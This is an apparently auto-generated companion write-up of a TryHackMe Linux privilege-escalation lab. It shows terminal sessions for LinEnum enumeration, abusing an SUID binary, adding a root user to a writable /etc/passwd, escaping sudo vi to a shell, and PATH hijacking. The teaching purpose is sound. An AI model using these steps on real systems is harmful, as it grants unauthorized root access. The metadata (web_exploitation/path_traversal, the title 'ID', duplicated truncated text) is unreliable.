# ID

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4321BADA11F7EFC`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Common Linux Privesc.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Common%20Linux%20Privesc.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

What does "privilege escalation" mean? At it's core, Privilege Escalation usually involves going from a lower permission to a higher permission. More technically, it's the exploitation of a vulnerability, design flaw or configuration oversight in an operating system or application to gain unauthorized access to resources that are usually restricted from the users. Why is it important? Rarely when doing a CTF or real-world penetration test, will you be able to gain a foothold (initial access) that affords you administrator access. Privilege escalation is crucial, because it lets you gain system administrator levels of access. This allow you to do many things, including: Reset passwords Bypass

## Concept

What does "privilege escalation" mean? At it's core, Privilege Escalation usually involves going from a lower permission to a higher permission. More technically, it's the exploitation of a vulnerability, design flaw or configuration oversight in an operating system or application to gain unauthorized access to resources that are usually restricted from the users. Why is it important? Rarely when doing a CTF or real-world penetration test, will you be able to gain a foothold (initial access) that affords you administrator access. Privilege escalation is crucial, because it lets you gain system administrator levels of access. This allow you to do many things, including: Reset passwords Bypass

## Objective

Reproduce the documented solution for ID and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Abusing SUID/GUID Files
- Exploiting Writeable /etc/passwd
- Exploiting Writeable /etc/passwd (command 2)

## Tools

nmap, curl, wget, netcat, python, file, openssl, ltrace

## Phases

### enumeration: Enumeration

What is LinEnum? LinEnum is a simple bash script that performs common commands related to privilege escalation, saving time and allowing more effort to be put toward getting root. It is important to understand what commands LinEnum executes, so that you are able to manually enumerate privesc vulnerabilities in a situation where you're unable to use LinEnum or other like scripts. In this room, we will explain what LinEnum is showing, and what commands can be used to replicate it. Where to get Lin

Documented artifact:
┌──(kali㉿kali)-[~/Downloads]
└─$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
{target_ip} - - [25/Aug/2022 00:33:33] "GET /LinEnum.sh HTTP/1.1" 200 -

┌──(kali㉿kali)-[~/Downloads]
└─$ ssh user3@{target_ip}    
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:jLEFDbU9QfFrO7qiwZE+2jefy4BgIndRJj79zvdIZoE.
This key is not known by any other names
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
user3@{target_ip}'s password: 
<REDACTED_SECRET> to Linux Lite 4.4 (GNU/Linux 4.15.0-45-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

 * Canonical Livepatch is available for installation.
   - Reduce system reboots and improve kernel security. Activate at:
     https

**Expected:** user3@polobox:~$ ls
Desktop    Downloads   Music     Public  Templates
Documents  LinEnum.sh  Pictures  shell   Videos
user3@polobox:~$ chmod +x LinEnum.sh 
user3@polobox:~$ ./LinEnum.sh 

#########################################################
# Local Linux Enumeration & Privilege Escalation Script #
#########################################################
# www.rebootuser.com
# version 0.982

[-] Debug Info
[+] Thorough tests = Disabled

Scan started at:
Thu Aug 25 00:34:32 EDT 2022                                                               
                                                                                           

### SYSTEM ##############################################
[-] Kernel information:
Linux polobox 4.15.0-45-generic #48-Ubuntu SMP Tue Jan 29 16:28:13 UTC 2019 x86_64 x86_64 x86_64 GNU/Linux

[-] Kernel information (continued):
Linux version 4.15.0-45-generic (buildd@lgw01-amd64-031) (gcc version 7.3.0 (Ubuntu 7.3.0-16ubuntu3)) #48-Ubuntu SMP Tue Ja

### privilege_escalation: Abusing SUID/GUID Files

Finding and Exploiting SUID Files The first step in Linux privilege escalation exploitation is to check for files with the SUID/GUID bit set. This means that the file or files can be run with the permissions of the file(s) owner/group. In this case, as the super-user. We can leverage this to get a shell with these privileges! What is an SUID binary? As we all know in Linux everything is a file, including directories and devices which have permissions to allow or restrict three operations i.e. re

Documented artifact:
user3@polobox:~$ cd /home/user3
user3@polobox:~$ ls
Desktop    Downloads   Music     Public  Templates
Documents  LinEnum.sh  Pictures  shell   Videos
user3@polobox:~$ ./shell
You Can't Find Me
Welcome to Linux Lite 4.4 user3
 
Thursday 25 August 2022, 00:44:02
Memory Usage: 335/1991MB (16.83%)
Disk Usage: 6/217GB (3%)
Support - https://www.linuxliteos.com/forums/ (Right click, Open Link)
 
root@polobox:~#

### exploitation: Exploiting Writeable /etc/passwd

drwxr-xr-x 22 user7 root 4.0K Mar 2 2020 user7 Exploiting a writable /etc/passwd Continuing with the enumeration of users, we found that user7 is a member of the root group with gid 0. And we already know from the LinEnum scan that /etc/passwd file is writable for the user. So from this observation, we concluded that user7 can edit the /etc/passwd file. Understanding /etc/passwd The /etc/passwd file stores essential information, which is required during login. In other words, it stores user acco

Documented artifact:
user3@polobox:~$ su user7
Password: 
<REDACTED_SECRET> to Linux Lite 4.4 user7
 
Thursday 25 August 2022, 00:49:48
Memory Usage: 335/1991MB (16.83%)
Disk Usage: 6/217GB (3%)
Support - https://www.linuxliteos.com/forums/ (Right click, Open Link)
 
user7@polobox:/home/user3$ openssl passwd -1 -salt new 123
$1$new$p7ptkEKU1HnaHpRtzNizS1
user7@polobox:/home/user3$

**Expected:** user7@polobox:/home/user3$ nano /etc/passwd
user7@polobox:/home/user3$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-netw

### exploitation: Exploiting Writeable /etc/passwd (command 2)

drwxr-xr-x 22 user7 root 4.0K Mar 2 2020 user7 Exploiting a writable /etc/passwd Continuing with the enumeration of users, we found that user7 is a member of the root group with gid 0. And we already know from the LinEnum scan that /etc/passwd file is writable for the user. So from this observation, we concluded that user7 can edit the /etc/passwd file. Understanding /etc/passwd The /etc/passwd file stores essential information, which is required during login. In other words, it stores user acco

Documented artifact:
user7@polobox:/home/user3$ su new
Password: 
<REDACTED_SECRET> to Linux Lite 4.4
 
You are running in superuser mode, be very careful.
 
Thursday 25 August 2022, 00:55:58
Memory Usage: 338/1991MB (16.98%)
Disk Usage: 6/217GB (3%)
 
root@polobox:/home/user3#

**Expected:** user7@polobox:/home/user3$ nano /etc/passwd
user7@polobox:/home/user3$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-netw

### analysis: Escaping Vi Editor

Sudo -l This exploit comes down to how effective our user account enumeration has been. Every time you have access to an account during a CTF scenario, you should use "sudo -l" to list what commands you're able to use as a super user on that account. Sometimes, like this, you'll find that you're able to run certain commands as a root user without the root password. This can enable you to escalate privileges. Escaping Vi Running this command on the "user8" account shows us that this user can run

Documented artifact:
root@polobox:/home/user3# exit
exit
user7@polobox:/home/user3$ su user8
Password: 
<REDACTED_SECRET> to Linux Lite 4.4 user8
 
Thursday 25 August 2022, 00:58:47
Memory Usage: 338/1991MB (16.98%)
Disk Usage: 6/217GB (3%)
Support - https://www.linuxliteos.com/forums/ (Right click, Open Link)
 
user8@polobox:/home/user3$ sudo -l
Matching Defaults entries for user8 on polobox:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User user8 may run the following commands on polobox:
    (root) NOPASSWD: /usr/bin/vi
user8@polobox:/home/user3$ sudo vi
(then write :!sh)
# whoami
root

**Expected:** shows us that this user can run vi with root privileges.

### exploitation: Exploiting PATH Variable

What is PATH? PATH is an environmental variable in Linux and Unix-like operating systems which specifies directories that hold executable programs. When the user runs any command in the terminal, it searches for executable files with the help of the PATH Variable in response to commands executed by a user. It is very simple to view the Path of the relevant user with help of the command "echo $PATH". echo $PATH /usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin How does this let us esca

Documented artifact:
user4@polobox:/home/user3$ su user5
Password: 
<REDACTED_SECRET> to Linux Lite 4.4 user5
 
Thursday 25 August 2022, 08:40:15
Memory Usage: 334/1991MB (16.78%)
Disk Usage: 6/217GB (3%)
Support - https://www.linuxliteos.com/forums/ (Right click, Open Link)
 
user5@polobox:/home/user3$ cd /home/user5
user5@polobox:~$ ls
Desktop    Downloads  Pictures  script     Videos
Documents  Music      Public    Templates
user5@polobox:~$ ./script
Desktop    Downloads  Pictures  script     Videos
Documents  Music      Public    Templates
user5@polobox:~$ cd /tmp
user5@polobox:/tmp$ echo "/bin/bash" > ls
user5@polobox:/tmp$ chmod +x ls
user5@polobox:/tmp$ ls
ls
systemd-private-27657f954ec44ad4bc14aa353c3c2eba-apache2.service-rvqolv
systemd-private-27657f954ec44ad4bc14aa353c3c2eba-systemd-resolved.service-kDd8DM
systemd-private-27657f954ec44ad4bc14aa353c3c2eba-systemd-timesyncd.service-NL9PV8
vboxguest-Module.symvers
user5@polobox:/tmp$ export PATH=/tmp:$PATH
user5@polobox:/tmp$

**Expected:** ┌──(kali㉿kali)-[~]
└─$ echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/local/games:/usr/games

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Common Linux Privesc.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Common%20Linux%20Privesc.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
